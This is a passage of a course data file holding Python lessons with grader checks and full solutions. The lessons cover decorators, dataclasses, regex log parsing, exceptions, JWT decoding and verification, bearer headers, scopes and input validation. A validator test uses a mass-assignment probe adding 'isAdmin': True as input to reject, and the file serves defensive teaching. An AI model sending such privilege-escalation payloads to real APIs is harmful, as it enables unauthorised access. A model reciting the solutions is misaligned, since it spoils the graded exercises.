      { title: "PEP 318 — Decorators", url: "https://peps.python.org/pep-0318/" },
      { title: "Python docs — functional programming HOWTO", url: "https://docs.python.org/3/howto/functional.html" },
      { title: "Real Python — generators", url: "https://realpython.com/introduction-to-python-generators/" },
    ],
    story: `Want to add logging, retries, or auditing to many functions without touching each one? That's a <b>decorator</b>.`,
    concept: `A decorator is a function that wraps another function:
<pre>import functools
def count_calls(fn):
    @functools.wraps(fn)
    def wrapper(*args, **kwargs):
        wrapper.calls += 1
        return fn(*args, **kwargs)
    wrapper.calls = 0
    return wrapper</pre>`,
    task: `Write a decorator <code>count_calls</code> that tracks how many times a function ran via a <code>.calls</code> attribute. Decorate <code>ping()</code> and call it 3 times.`,
    starter: `import functools\n\n# define count_calls, decorate ping, call it 3 times\n`,
    check: `
if 'ping' not in globals() or not callable(ping):
    _feedback = "Define and decorate a function ping()."
elif getattr(ping, "calls", None) == 3:
    _passed = True; _feedback = "Reusable cross-cutting behavior — decorators are everywhere in real code. 🎁"
else:
    _feedback = f"ping.calls should be 3 after calling ping() three times. Got {getattr(ping, 'calls', None)}."
`,
    hints: ["wrapper.calls starts at 0 and += 1 each call.", "Apply with @count_calls above def ping():", "Call ping() three times at the end."],
    solution: `import functools\n\ndef count_calls(fn):\n    @functools.wraps(fn)\n    def wrapper(*args, **kwargs):\n        wrapper.calls += 1\n        return fn(*args, **kwargs)\n    wrapper.calls = 0\n    return wrapper\n\n@count_calls\ndef ping():\n    return "pong"\n\nping()\nping()\nping()\nprint(ping.calls)`,
  },
  {
    id: "l38", world: "w8", title: "Dataclasses", xp: 110,
    deepDive: `A <b>dataclass</b> turns a class into a typed record with auto-generated <code>__init__</code>, <code>__repr__</code>, and <code>__eq__</code> — far less boilerplate than a hand-written class, and far clearer than a loose dict:
<pre>from dataclasses import dataclass

@dataclass
class Device:
    name: str
    os: str
    compliant: bool = False     # default value

d = Device("LAPTOP-01", "Windows", True)
d.name            # attribute access, with IDE autocomplete
d == Device("LAPTOP-01", "Windows", True)   # True (value equality)</pre>`,
    examples: [
      `<b>vs dict:</b> <code>d.name</code> (typo-safe, autocompleted) beats <code>d["name"]</code> (typos become silent KeyErrors).`,
      `<b>Extras:</b> <code>@dataclass(frozen=True)</code> makes it immutable/hashable; <code>field(default_factory=list)</code> for safe list defaults.`,
    ],
    pitfalls: [
      `Mutable defaults need <code>field(default_factory=list)</code>, not <code>= []</code> (same trap as function defaults).`,
      `Dataclasses don't validate types at runtime — the annotations are hints; add checks if you need enforcement.`,
      `Overusing classes for trivial throwaway data — a dict/tuple is fine for a one-off.`,
    ],
    why: `Dataclasses are the modern way to model records and signal clean, typed Python. "dict vs dataclass?" is a common design discussion — dataclasses win for structured, reused records.`,
    keyPoints: [
      "@dataclass auto-generates init/repr/eq from typed fields.",
      "Attribute access is typo-safe and IDE-friendly vs dicts.",
      "Use default_factory for mutable defaults; frozen=True for immutability.",
    ],
    references: [
      { title: "Python docs — dataclasses", url: "https://docs.python.org/3/library/dataclasses.html" },
      { title: "PEP 557 — Data Classes", url: "https://peps.python.org/pep-0557/" },
      { title: "Python docs — functional programming HOWTO", url: "https://docs.python.org/3/howto/functional.html" },
      { title: "Real Python — generators", url: "https://realpython.com/introduction-to-python-generators/" },
    ],
    story: `Dictionaries are loose. A <b>dataclass</b> gives you a typed, self-documenting object with almost no boilerplate.`,
    concept: `<pre>from dataclasses import dataclass

@dataclass
class Device:
    name: str
    os: str
    compliant: bool

d = Device("LAPTOP-01", "Windows", True)
d.name   # "LAPTOP-01"</pre>`,
    task: `Define a <code>Device</code> dataclass with fields <code>name</code>, <code>os</code>, <code>compliant</code>. Create <code>d = Device("LAPTOP-01", "Windows", True)</code>.`,
    starter: `from dataclasses import dataclass\n\n# define Device, then create d\n`,
    check: `
if 'd' not in globals():
    _feedback = "Create an instance named d."
elif getattr(d, "name", None) == "LAPTOP-01" and getattr(d, "os", None) == "Windows" and getattr(d, "compliant", None) is True:
    _passed = True; _feedback = "Typed, clean objects with zero boilerplate. 🧱"
else:
    _feedback = "d should be Device('LAPTOP-01','Windows',True) with .name/.os/.compliant."
`,
    hints: ["Decorate the class with @dataclass.", "Fields use type hints: name: str", 'Create an instance by calling the class with its three field values in order.'],
    solution: `from dataclasses import dataclass\n\n@dataclass\nclass Device:\n    name: str\n    os: str\n    compliant: bool\n\nd = Device("LAPTOP-01", "Windows", True)\nprint(d)`,
  },
  {
    id: "l39", world: "w8", title: "Regex on Logs", xp: 130,
    deepDive: `<b>Regular expressions</b> match text patterns — the backbone of log parsing and detection signatures. The <code>re</code> module:
<pre>import re
re.search(pattern, text)     # first match anywhere (or None)
re.findall(pattern, text)    # all matches as a list
re.match(pattern, text)      # match at the start only

# common tokens
\\d  digit   \\w  word char   \\s  space   .  any char
+  1+   *  0+   ?  0/1   {3}  exactly 3
()  capture group   |  or   ^ $  start/end</pre>
<p>Use <b>raw strings</b> (<code>r"..."</code>) so backslashes aren't eaten by Python before regex sees them.</p>`,
    examples: [
      `<b>IPv4:</b> <code>re.findall(r"\\d+\\.\\d+\\.\\d+\\.\\d+", log)</code> pulls every IP-looking token.`,
      `<b>Capture groups:</b> <code>re.search(r"user=(\\w+)", line).group(1)</code> extracts just the username.`,
    ],
    pitfalls: [
      `Forgetting <code>r"..."</code> — <code>"\\d"</code> vs <code>r"\\d"</code> bites everyone; always use raw strings for patterns.`,
      `Over-broad patterns match too much (e.g., the naive IP regex also matches 999.999.999.999) — tighten when precision matters.`,
      `<b>ReDoS:</b> catastrophic backtracking on hostile input can hang — avoid nested quantifiers on untrusted data.`,
    ],
    why: `Log parsing, IOC extraction, and writing/reading detection rules (Sigma, YARA-ish) all lean on regex. It's a near-guaranteed part of any blue-team scripting screen.`,
    keyPoints: [
      "re.search/findall/match; raw strings r\"...\" for patterns.",
      "Core tokens: \\d \\w \\s, quantifiers + * ? {n}, groups ( ).",
      "Beware over-broad patterns and ReDoS on untrusted input.",
    ],
    references: [
      { title: "Python docs — re module", url: "https://docs.python.org/3/library/re.html" },
      { title: "Python HOWTO — Regular expressions", url: "https://docs.python.org/3/howto/regex.html" },
      { title: "Python docs — functional programming HOWTO", url: "https://docs.python.org/3/howto/functional.html" },
      { title: "Real Python — generators", url: "https://realpython.com/introduction-to-python-generators/" },
    ],
    story: `Log parsing is bread-and-butter security work. Pull every IP out of a log line with <code>re</code>.`,
    concept: `<pre>import re
re.findall(r"\\d+\\.\\d+\\.\\d+\\.\\d+", text)  # all IPv4-looking strings</pre>
<code>\\d+</code> = digits, <code>\\.</code> = literal dot. <code>findall</code> returns every match.`,
    task: `From <code>log</code>, extract all IPv4 addresses into <code>ips</code> (expect <code>['10.0.0.5', '192.168.1.20']</code>).`,
    starter: `import re\nlog = "2026-11-13 login from 10.0.0.5 failed; retry from 192.168.1.20"\n\n# ips = ?\n`,
    check: `
if 'ips' not in globals():
    _feedback = "Create ips."
elif ips == ["10.0.0.5", "192.168.1.20"]:
    _passed = True; _feedback = "Regex log-parsing unlocked — half of blue-team scripting. 🔎"
else:
    _feedback = f"Expected ['10.0.0.5','192.168.1.20'], got {ips}."
`,
    hints: ["Use re.findall with a digit-dot pattern.", 'Pattern: r"\\d+\\.\\d+\\.\\d+\\.\\d+"', 'Use re.findall with an IPv4-shaped pattern (four dot-separated digit runs) to pull every address out of the log.'],
    solution: `import re\nlog = "2026-11-13 login from 10.0.0.5 failed; retry from 192.168.1.20"\n\nips = re.findall(r"\\d+\\.\\d+\\.\\d+\\.\\d+", log)\nprint(ips)`,
  },
  {
    id: "l40", world: "w8", title: "Custom Exceptions", xp: 120,
    deepDive: `Defining your own exception types makes failures <b>specific and catchable</b>. Subclass <code>Exception</code>:
<pre>class ComplianceError(Exception):
    "Raised when a device fails policy."

def enforce(device):
    if not device["compliant"]:
        raise ComplianceError(f"{device['name']} is non-compliant")
    return True

try:
    enforce(dev)
except ComplianceError as e:
    log.warning(e)   # handle just this failure type</pre>
<p>Callers can catch <code>ComplianceError</code> specifically without swallowing unrelated bugs. A small exception hierarchy (a base <code>AppError</code> with subclasses) scales cleanly.</p>`,
    examples: [
      `<b>Domain errors:</b> <code>TokenExpiredError</code>, <code>RateLimitedError</code>, <code>PolicyViolation</code> — each caught and handled differently.`,
      `<b>Hierarchy:</b> <code>class AppError(Exception)</code> → subclasses, so callers can catch broad (<code>AppError</code>) or narrow.`,
    ],
    pitfalls: [
      `Raising bare <code>Exception</code> forces callers to catch everything — define specific types.`,
      `Catching your custom error with a bare <code>except:</code> defeats the purpose.`,
      `Putting logic in <code>__init__</code> of an exception — keep them simple data carriers.`,
    ],
    why: `Clean error design (custom types, a small hierarchy, specific handling) is a senior signal. Interviewers notice when you model failures instead of returning error strings or None.`,
    keyPoints: [
      "Subclass Exception for specific, catchable failures.",
      "Catch narrow types; use a base class for grouping.",
      "Exceptions are data carriers — keep them simple.",
    ],
    references: [
      { title: "Python Tutorial — User-defined exceptions", url: "https://docs.python.org/3/tutorial/errors.html#user-defined-exceptions" },
      { title: "Python docs — Exception hierarchy", url: "https://docs.python.org/3/library/exceptions.html#exception-hierarchy" },
      { title: "Python docs — functional programming HOWTO", url: "https://docs.python.org/3/howto/functional.html" },
      { title: "Real Python — generators", url: "https://realpython.com/introduction-to-python-generators/" },
    ],
    story: `Good automation fails loudly and specifically. Define your own exception type and handle it.`,
    concept: `<pre>class ComplianceError(Exception):
    pass

def enforce(device):
    if not device["compliant"]:
        raise ComplianceError("device not compliant")
    return True</pre>
Catch it with <code>try/except ComplianceError</code>.`,
    task: `Define <code>ComplianceError</code> and <code>enforce(device)</code> (raises it when not compliant, else returns True). Then catch it for a non-compliant device and set <code>caught = True</code>.`,
    starter: `# define ComplianceError + enforce, then catch it\n`,
    check: `
if 'ComplianceError' not in globals() or not isinstance(ComplianceError, type) or not issubclass(ComplianceError, Exception):
    _feedback = "Define a ComplianceError exception class."
elif 'enforce' not in globals() or not callable(enforce):
    _feedback = "Define enforce(device)."
else:
    try:
        _ok = enforce({"compliant": True})
    except Exception:
        _ok = None
    if _ok is True and globals().get("caught") is True:
        _passed = True; _feedback = "Precise, catchable failures — production-grade error handling. 🧯"
    else:
        _feedback = "enforce(compliant) should return True, and catching a non-compliant device should set caught=True."
`,
    hints: ["class ComplianceError(Exception): pass", "raise ComplianceError(...) when not compliant", "Wrap enforce({'compliant': False}) in try/except ComplianceError and set caught = True"],
    solution: `class ComplianceError(Exception):\n    pass\n\ndef enforce(device):\n    if not device["compliant"]:\n        raise ComplianceError("device not compliant")\n    return True\n\ncaught = False\ntry:\n    enforce({"compliant": False})\nexcept ComplianceError:\n    caught = True\nprint(caught)`,
  },

  {
    id: "c7", world: "w8", title: "Capstone: Log Parser Pipeline", xp: 180,
    story: `No hints. Build a small parsing pipeline: a dataclass record, a generator that parses raw lines, and an aggregation.`,
    deepDive: `Compose advanced-Python pieces: a <code>@dataclass</code> for structure, a <b>generator</b> to stream lines lazily, and parsing (split or <code>re</code>) to extract fields. Then tally the results.`,
    why: `Streaming + structured records + parsing is exactly how real log processors are built, and it shows command of the advanced stdlib.`,
    keyPoints: ["@dataclass gives a clean typed record.", "A generator streams lines without loading all into memory.", "Aggregate into a dict tally."],
    references: [
      { title: "Python docs — dataclasses", url: "https://docs.python.org/3/library/dataclasses.html" },
      { title: "Python docs — functional programming HOWTO", url: "https://docs.python.org/3/howto/functional.html" },
      { title: "Real Python — generators", url: "https://realpython.com/introduction-to-python-generators/" },
    ],
    concept: `Parse lines like <code>"WARNING db-1"</code> into dataclass records via a generator, then count by level.`,
    task: `Each line in <code>raw</code> is <code>"LEVEL host"</code>. Using a <code>@dataclass</code> and a generator, parse them and build <code>by_level</code> = dict of level → count.`,
    starter: `import re\nfrom dataclasses import dataclass\nraw = ["INFO web-1", "WARNING db-1", "ERROR db-1", "WARNING web-2", "INFO web-1"]\n\n# by_level = ?\n`,
    check: `
if 'by_level' not in globals():
    _feedback = "Create by_level."
elif by_level == {"INFO": 2, "WARNING": 2, "ERROR": 1}:
    _passed = True; _feedback = "🏆 A real parsing pipeline: dataclass + generator + aggregation."
else:
    _feedback = f"Expected {{'INFO': 2, 'WARNING': 2, 'ERROR': 1}}. Got {globals().get('by_level')!r}."
`,
    hints: [],
    solution: `from dataclasses import dataclass\nraw = ["INFO web-1", "WARNING db-1", "ERROR db-1", "WARNING web-2", "INFO web-1"]\n\n@dataclass\nclass Entry:\n    level: str\n    host: str\n\ndef parse(lines):\n    for line in lines:\n        parts = line.split()\n        if len(parts) >= 2:\n            yield Entry(parts[0], parts[1])\n\nby_level = {}\nfor e in parse(raw):\n    by_level[e.level] = by_level.get(e.level, 0) + 1\nprint(by_level)`,
  },

  /* ================= WORLD 9: API SECURITY ================= */
  {
    id: "l41", world: "w9", title: "Decode a JWT", xp: 130,
    deepDive: `A <b>JWT</b> (JSON Web Token) is three base64url parts joined by dots: <code>header.payload.signature</code>.
<pre>eyJhbGci...   .   eyJzdWIi...   .   c2lnbmF0dXJl
  header            payload            signature</pre>
<p>The <b>payload</b> is just base64-encoded JSON holding <b>claims</b> — <code>sub</code> (subject), <code>exp</code> (expiry), <code>aud</code> (audience), <code>iss</code> (issuer), roles/scopes. Decode it with base64 (fixing padding to a multiple of 4):</p>
<pre>part = token.split(".")[1]
part += "=" * (-len(part) % 4)
claims = json.loads(base64.urlsafe_b64decode(part))</pre>`,
    examples: [
      `<b>Read a claim:</b> after decoding, <code>claims["role"]</code> or <code>claims["exp"]</code>.`,
      `<b>Anyone can read it:</b> paste a token into jwt.io and see the payload — JWTs are encoded, NOT encrypted. Never put secrets in a JWT payload.`,
    ],
    pitfalls: [
      `base64url needs padding fixed (<code>+= "=" * (-len(p) % 4)</code>) or decode fails.`,
      `The payload is readable by anyone — it's not confidential.`,
      `Decoding tells you what the token <i>claims</i>, not that it's genuine (next lesson).`,
    ],
    why: `"What's inside a JWT and how do you read it?" is a standard API-auth question. Knowing it's three base64 parts and the payload isn't secret is the baseline.`,
    keyPoints: [
      "JWT = header.payload.signature (base64url).",
      "Payload holds claims: sub/exp/aud/iss/roles.",
      "Encoded, not encrypted — readable by anyone, no secrets inside.",
    ],
    references: [
      { title: "RFC 7519 — JSON Web Token", url: "https://datatracker.ietf.org/doc/html/rfc7519" },
      { title: "jwt.io — JWT debugger & intro", url: "https://jwt.io/introduction" },
      { title: "jwt.io — JSON Web Tokens", url: "https://jwt.io/" },
      { title: "OWASP API Security Top 10", url: "https://owasp.org/www-project-api-security/" },
    ],
    story: `🔑 APIs hand you a JWT. Its middle segment is just base64 JSON — let's read the claims.`,
    concept: `A JWT is <code>header.payload.signature</code>. Decode the payload (segment 1) — remember base64 needs padding:
<pre>import base64, json
part = token.split(".")[1]
part += "=" * (-len(part) % 4)   # fix padding
claims = json.loads(base64.urlsafe_b64decode(part))</pre>`,
    task: `Decode the JWT's payload into <code>claims</code> and read the <code>role</code> into <code>role</code> (expect <code>"admin"</code>).`,
    starter: `import base64, json\ntoken = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJ1MSIsInJvbGUiOiJhZG1pbiIsImF1ZCI6ImludHVuZS1hcGkiLCJleHAiOjk5OTk5OTk5OTl9.c2lnbmF0dXJl"\n\n# decode payload -> claims, then role\n`,
    check: `
if globals().get("role") == "admin" and isinstance(globals().get("claims"), dict):
    _passed = True; _feedback = "Decoded the claims! Next lesson: why decoding ALONE is dangerous. 🔓"
else:
    _feedback = 'Split on ".", take index 1, pad to a multiple of 4, base64.urlsafe_b64decode, json.loads, then claims["role"].'
`,
    hints: ["token.split('.')[1] is the payload.", 'Pad: part += "=" * (-len(part) % 4)', 'Base64-decode the payload segment, JSON-parse it, then read the role claim from the resulting dict.'],
    solution: `import base64, json\ntoken = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJ1MSIsInJvbGUiOiJhZG1pbiIsImF1ZCI6ImludHVuZS1hcGkiLCJleHAiOjk5OTk5OTk5OTl9.c2lnbmF0dXJl"\n\npart = token.split(".")[1]\npart += "=" * (-len(part) % 4)\nclaims = json.loads(base64.urlsafe_b64decode(part))\nrole = claims["role"]\nprint(role)`,
  },
  {
    id: "l42", world: "w9", title: "Verify, Don't Trust", xp: 130,
    deepDive: `Decoding ≠ trusting. Before acting on a JWT you must <b>verify</b>:
<ul>
<li><b>Signature</b> — recompute it with the issuer's key; a forged payload won't match.</li>
<li><b>exp / nbf</b> — not expired, not used before valid.</li>
<li><b>aud</b> — the token is for <i>your</i> API, not another service.</li>
<li><b>iss</b> — issued by the identity provider you trust.</li>
</ul>
<pre>valid = claims["exp"] > now_ts and claims["aud"] == "my-api"
# real code: use a vetted library that also checks the signature</pre>
<p>Always use a maintained JWT library — never roll your own crypto.</p>`,
    examples: [
      `<b>Expired token:</b> <code>exp</code> in the past → reject, even if the signature is valid.`,
      `<b>Wrong audience:</b> a token minted for <code>service-b</code> must be rejected by <code>service-a</code>.`,
    ],
    pitfalls: [
      `<b>alg: none / alg-confusion attacks:</b> accepting a token with no/altered algorithm lets attackers forge tokens — pin the expected algorithm.`,
      `Trusting decoded claims without signature verification is the classic broken-auth bug.`,
      `Skipping <code>exp</code>/<code>aud</code> checks — a stolen or cross-service token then works.`,
    ],
    why: `Broken authentication (OWASP API #2) is a top real-world API flaw. "Decode vs verify" and the alg:none attack are exactly what strong candidates can explain.`,
    keyPoints: [
      "Verify signature + exp + aud + iss before trusting a token.",
      "Pin the algorithm to defeat alg:none / alg-confusion.",
      "Use a vetted library; never hand-roll JWT crypto.",
    ],
    references: [
      { title: "OWASP API Security Top 10", url: "https://owasp.org/API-Security/editions/2023/en/0x11-t10/" },
      { title: "Auth0 — JWT best current practices", url: "https://auth0.com/docs/secure/tokens/json-web-tokens/json-web-token-best-practices" },
      { title: "jwt.io — JSON Web Tokens", url: "https://jwt.io/" },
      { title: "OWASP API Security Top 10", url: "https://owasp.org/www-project-api-security/" },
    ],
    story: `Decoding a JWT proves nothing — anyone can forge the payload. You must validate claims (and, really, the signature). Start with expiry + audience.`,
    concept: `Never trust an unverified token. At minimum check it hasn't expired and is meant for your API:
<pre>valid = claims["exp"] > now_ts and claims["aud"] == "intune-api"</pre>`,
    task: `Given <code>claims</code> (expired!) and <code>now_ts</code>, set <code>valid</code> = token not expired AND audience is <code>"intune-api"</code>. (It should come out <code>False</code>.)`,
    starter: `claims = {"aud": "intune-api", "exp": 1000}\nnow_ts = 2000\n\n# valid = ?\n`,
    check: `
if 'valid' not in globals():
    _feedback = "Create valid."
elif valid is False:
    _passed = True; _feedback = "Rejected an expired token — exactly right. Decode != verify. 🛡️"
elif valid is True:
    _feedback = "exp (1000) is before now_ts (2000), so the token is EXPIRED — valid should be False."
else:
    _feedback = "valid should be a boolean from two checks: exp > now_ts AND aud == 'intune-api'."
`,
    hints: ["Expired means claims['exp'] <= now_ts.", "Combine with 'and'.", 'The token is valid only when it has not expired AND its audience matches — combine both checks with and.'],
    solution: `claims = {"aud": "intune-api", "exp": 1000}\nnow_ts = 2000\n\nvalid = claims["exp"] > now_ts and claims["aud"] == "intune-api"\nprint(valid)`,
  },
  {
    id: "l43", world: "w9", title: "Bearer Token Header", xp: 110,
    deepDive: `Once you have an access token you present it on each request in the <b>Authorization</b> header using the Bearer scheme:
<pre>headers = {"Authorization": f"Bearer {token}"}
requests.get(url, headers=headers)   # real-world</pre>
<p>"Bearer" means "whoever holds this token can use it" — so the token is a credential. Protect it: send only over <b>TLS</b>, keep it short-lived, and never log it or put it in a URL.</p>`,
    examples: [
      `<b>Header shape:</b> <code>{"Authorization": "Bearer eyJhbGci..."}</code>.`,
      `<b>Refresh pattern:</b> cache the token, reuse until near expiry, then re-authenticate — don't fetch a new token per call.`,
    ],
    pitfalls: [
      `Putting the token in the <b>URL/query string</b> — it lands in logs, history, and referrer headers. Use the header.`,
      `Logging request headers verbatim leaks the token — redact Authorization in logs.`,
      `Sending it over plain HTTP — a bearer token on the wire in cleartext is game over.`,
    ],
    why: `Every authenticated API call uses this header. Interviewers check you know "Bearer = credential" and the hygiene (TLS only, never log, short-lived).`,
    keyPoints: [
      "Authorization: Bearer <token> on each request.",
      "The token is a credential — TLS only, never in URLs or logs.",
      "Cache + refresh near expiry; don't re-auth every call.",
    ],
    references: [
      { title: "RFC 6750 — Bearer Token Usage", url: "https://datatracker.ietf.org/doc/html/rfc6750" },
      { title: "OWASP — Secrets in logs (Logging cheat sheet)", url: "https://cheatsheetseries.owasp.org/cheatsheets/Logging_Cheat_Sheet.html" },
      { title: "jwt.io — JSON Web Tokens", url: "https://jwt.io/" },
      { title: "OWASP API Security Top 10", url: "https://owasp.org/www-project-api-security/" },
    ],
    story: `To call a protected API you attach your token as a Bearer header. Get a token, build the header.`,
    concept: `<pre>token = graph.authenticate(client_id, secret, tenant)
headers = {"Authorization": f"Bearer {token}"}</pre>`,
    task: `Authenticate <code>graph</code>, then build <code>headers</code> with an <code>Authorization: Bearer &lt;token&gt;</code> entry.`,
    starter: `# authenticate, then build the headers dict\n`,
    check: `
_h = globals().get("headers")
if not isinstance(_h, dict) or "Authorization" not in _h:
    _feedback = "Create a headers dict with an 'Authorization' key."
elif _h["Authorization"].startswith("Bearer ") and graph.token and _h["Authorization"].endswith(graph.token):
    _passed = True; _feedback = "Properly authenticated API call header. 🔐"
else:
    _feedback = 'headers = {"Authorization": f"Bearer {token}"} after graph.authenticate(...).'
`,
    hints: ["token = graph.authenticate('app','secret','tenant')", 'Use an f-string: f"Bearer {token}"', 'Build a headers dict whose Authorization value is the word Bearer followed by the token.'],
    solution: `token = graph.authenticate("app-1234", "secret", "contoso")\nheaders = {"Authorization": f"Bearer {token}"}\nprint(headers)`,
  },
  {
    id: "l44", world: "w9", title: "Check the Scope", xp: 120,
    deepDive: `<b>Authentication</b> (who you are) is not <b>authorization</b> (what you may do). A valid token still must carry the right <b>scope</b>/permission for the action:
<pre>def require_scope(granted, needed):
    return needed in granted

# e.g. a read token must NOT be able to delete
require_scope(token_scopes, "DeviceManagementManagedDevices.ReadWrite.All")</pre>
<p>Grant the <b>least privilege</b> needed. Scopes (OAuth) and roles (RBAC) both narrow what an authenticated caller can reach.</p>`,
    examples: [
      `<b>Read vs write:</b> a token with only <code>...Read.All</code> is rejected for a PATCH that needs <code>...ReadWrite.All</code>.`,
      `<b>Per-endpoint check:</b> the admin route verifies an <code>admin</code> role/scope before proceeding.`,
    ],
    pitfalls: [
      `Checking only that the token is <i>valid</i> (authn) but not that it's <i>allowed</i> (authz) — that's broken function-level authorization (OWASP API #5).`,
      `Requesting over-broad scopes "to be safe" — violates least privilege and widens blast radius if leaked.`,
      `Confusing scopes (what the app may do) with per-object ownership (IDOR/BOLA — a separate check).`,
    ],
    why: `"Difference between authentication and authorization?" is a guaranteed question. Enforcing least-privilege scopes per action is the practical answer interviewers want.`,
    keyPoints: [
      "Authn ≠ authz — verify the token AND the required scope/role.",
      "Least privilege: request and require only the needed scope.",
      "Function-level authz (scope) is distinct from object-level (ownership).",
    ],
    references: [
      { title: "OAuth 2.0 — Scopes", url: "https://oauth.net/2/scope/" },
      { title: "OWASP API5 — Broken Function Level Authorization", url: "https://owasp.org/API-Security/editions/2023/en/0xa5-broken-function-level-authorization/" },
      { title: "jwt.io — JSON Web Tokens", url: "https://jwt.io/" },
      { title: "OWASP API Security Top 10", url: "https://owasp.org/www-project-api-security/" },
    ],
    story: `A valid token still shouldn't do everything. Enforce least privilege by checking granted scopes.`,
    concept: `<pre>def require_scope(granted, needed):
    return needed in granted</pre>
OAuth scopes (like <code>DeviceManagementManagedDevices.Read.All</code>) limit what a token may do.`,
    task: `Write <code>require_scope(granted, needed)</code> returning True only if <code>needed</code> is in <code>granted</code>. Then set <code>allowed = require_scope(granted, "DeviceManagementManagedDevices.Read.All")</code>.`,
    starter: `granted = ["DeviceManagementManagedDevices.Read.All", "User.Read"]\n\n# define require_scope, then set allowed\n`,
    check: `
if 'require_scope' not in globals() or not callable(require_scope):
    _feedback = "Define require_scope(granted, needed)."
elif require_scope(["a", "b"], "b") is True and require_scope(["a"], "z") is False and globals().get("allowed") is True:
    _passed = True; _feedback = "Least-privilege authorization in two lines. 🎯"
else:
    _feedback = "require_scope should return (needed in granted), and allowed should be True."
`,
    hints: ["return needed in granted", "Call it with the Read.All scope.", 'Call your scope check with the granted list and the Read.All scope, keeping the boolean result.'],
    solution: `granted = ["DeviceManagementManagedDevices.Read.All", "User.Read"]\n\ndef require_scope(granted, needed):\n    return needed in granted\n\nallowed = require_scope(granted, "DeviceManagementManagedDevices.Read.All")\nprint(allowed)`,
  },
  {
    id: "l45", world: "w9", title: "Validate the Input", xp: 140,
    deepDive: `Never trust client input. Validate with an <b>allowlist</b>: accept only known fields, of the right type, within bounds — reject everything else.
<pre>ALLOWED = {"name", "os"}
def validate(payload):
    if set(payload) - ALLOWED:          # any unexpected key?
        return False                    # blocks mass assignment
    return isinstance(payload.get("name"), str)</pre>
<p>Allowlisting (define what's valid) beats blocklisting (chase what's bad). Real apps use schema validators like <b>pydantic</b> for this.</p>`,
    examples: [
      `<b>Mass assignment blocked:</b> a payload sneaking <code>{"isAdmin": true}</code> has an unexpected key → rejected.`,
      `<b>Type/bounds:</b> reject a <code>port</code> that isn't an int in 1–65535, or a name over N chars.`,
    ],
    pitfalls: [
      `<b>Mass assignment:</b> binding a whole request body onto your object lets attackers set fields they shouldn't (roles, flags).`,
      `Blocklists always miss a case — allowlist the valid shape instead.`,
      `Validating format but not <i>authorization</i> (can this user set this field at all?) — do both.`,
    ],
    why: `Input validation underpins injection defense and mass-assignment prevention (OWASP API #6). Allowlist + schema validation is the modern, interview-ready answer.`,
    keyPoints: [
      "Allowlist fields/types/bounds; reject unexpected keys.",
      "Allowlisting > blocklisting for untrusted input.",
      "Prevents mass assignment and feeds injection defense.",
    ],
    references: [
      { title: "OWASP — Input Validation Cheat Sheet", url: "https://cheatsheetseries.owasp.org/cheatsheets/Input_Validation_Cheat_Sheet.html" },
      { title: "pydantic — Data validation", url: "https://docs.pydantic.dev/latest/" },
      { title: "jwt.io — JSON Web Tokens", url: "https://jwt.io/" },
      { title: "OWASP API Security Top 10", url: "https://owasp.org/www-project-api-security/" },
    ],
    story: `Never trust client input. Reject unexpected fields (mass-assignment) and wrong types before acting on a payload.`,
    concept: `Allowlist the fields you accept:
<pre>ALLOWED = {"name", "os"}
def validate(payload):
    if set(payload) - ALLOWED:   # any extra keys?
        return False
    return isinstance(payload.get("name"), str)</pre>
An attacker adding <code>"isAdmin": true</code> must be rejected.`,
    task: `Write <code>validate(payload)</code> that returns True only if keys are a subset of <code>{"name","os"}</code> AND <code>name</code> is a string. Extra keys or bad types → False.`,
    starter: `ALLOWED = {"name", "os"}\n\n# define validate(payload)\n`,
    check: `
if 'validate' not in globals() or not callable(validate):
    _feedback = "Define validate(payload)."
else:
    _a = validate({"name": "X", "os": "Windows"})
    _b = validate({"name": "X", "os": "Windows", "isAdmin": True})
    _c = validate({"name": 123})
    if _a is True and _b is False and _c is False:
        _passed = True; _feedback = "Mass-assignment blocked, types enforced. This stops real breaches. 🧰"
    else:
        _feedback = f"Expected True/False/False, got {_a}/{_b}/{_c}. Reject extra keys and non-string names."
`,
    hints: ["Extra keys: set(payload) - ALLOWED should be empty.", "Type check: isinstance(payload.get('name'), str)", "Return False if extra keys OR name isn't a str."],
    solution: `ALLOWED = {"name", "os"}\n\ndef validate(payload):\n    if set(payload) - ALLOWED:\n        return False\n    return isinstance(payload.get("name"), str)\n\nprint(validate({"name": "X", "os": "Windows"}))`,
  },

  {
    id: "c8", world: "w9", title: "Capstone: Token Gatekeeper", xp: 180,
    story: `No hints. Build the authorization check that guards an API: present, unexpired, and correctly scoped — or denied.`,
    deepDive: `Real authZ fails closed and checks three things: the token exists, it hasn't expired (compare its expiry to now), and it carries the required scope. Any failure → deny.`,
    why: `"Write the check that authorizes this request" is a core API-security question. Presence + expiry + scope, defaulting to deny, is the expected answer.`,
    keyPoints: ["Fail closed: deny unless all checks pass.", "Compare token expiry against 'now'.", "Require the specific scope, not just any token."],
    references: [
      { title: "OAuth 2.0 — scopes", url: "https://oauth.net/2/scope/" },
      { title: "jwt.io — JSON Web Tokens", url: "https://jwt.io/" },
      { title: "OWASP API Security Top 10", url: "https://owasp.org/www-project-api-security/" },
    ],
    concept: `Write <code>is_allowed(token, scope, now)</code>: True only if token is non-empty, <code>token["exp"] &gt; now</code>, and <code>scope</code> is in <code>token["scopes"]</code>.`,
    task: `Write <code>is_allowed(token, required_scope, now)</code> enforcing presence, expiry and scope. Set <code>allowed</code> = the result for <code>token</code> with scope <code>"devices.write"</code>, and <code>blocked</code> = the result for <code>expired_token</code> with the same scope.`,
    starter: `from datetime import datetime\nnow = datetime(2026, 11, 13)\ntoken = {"sub": "svc-1", "scopes": ["devices.read", "devices.write"], "exp": datetime(2027, 1, 1)}\nexpired_token = {"sub": "svc-1", "scopes": ["devices.write"], "exp": datetime(2026, 1, 1)}\n\n# define is_allowed; set allowed and blocked\n`,
    check: `
if 'allowed' not in globals() or 'blocked' not in globals():
    _feedback = "Create allowed and blocked via is_allowed."
elif allowed is True and blocked is False:
    _passed = True; _feedback = "🏆 Fails closed, checks expiry and scope — a correct API gatekeeper."
else:
    _feedback = f"Expected allowed True (valid) and blocked False (expired). Got allowed={globals().get('allowed')!r}, blocked={globals().get('blocked')!r}."
`,
    hints: [],
